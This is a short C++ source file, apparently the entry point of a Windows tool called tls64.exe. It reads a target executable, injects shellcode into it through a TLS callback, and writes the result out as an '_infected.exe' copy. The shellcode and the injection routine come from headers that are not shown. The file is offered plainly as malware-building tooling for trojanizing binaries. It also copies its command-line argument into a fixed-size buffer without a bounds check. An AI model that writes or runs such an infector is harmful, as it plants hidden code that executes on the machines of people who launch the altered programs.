#include <iostream>
#include <Windows.h>
#include "misc.h"
#include "shellcode.h"
#include "tlsInject.h"

int main(int argc, char** argv) {
    // Check command line arguments
    if (argc != 2) {
        puts("usage: tls64.exe [path/to/file]");
        return 0;
    }

    // Parse target file path
    char pathToTarget[MAX_PATH] = { 0 };
    strcpy(pathToTarget, argv[1]);

    // Read target file into buffer
    char* buff;
    size_t fileSize;
    if (!readBinFile(pathToTarget, &buff, fileSize)) {
        puts("[!] selected file not found.");
        return 0;
    }

    // Create infected file path (original name + _infected.exe)
    strcpy(strrchr(pathToTarget, '.'), "_infected.exe");

    // Perform TLS injection and report result
    printf(tlsInject(buff, shellcode, shellcodeLen, pathToTarget) ?
        "[+] file save as %s!\n[+] tls inject done.\n" :
        "[!] tls inject fail.",
        pathToTarget);

    return 0;
}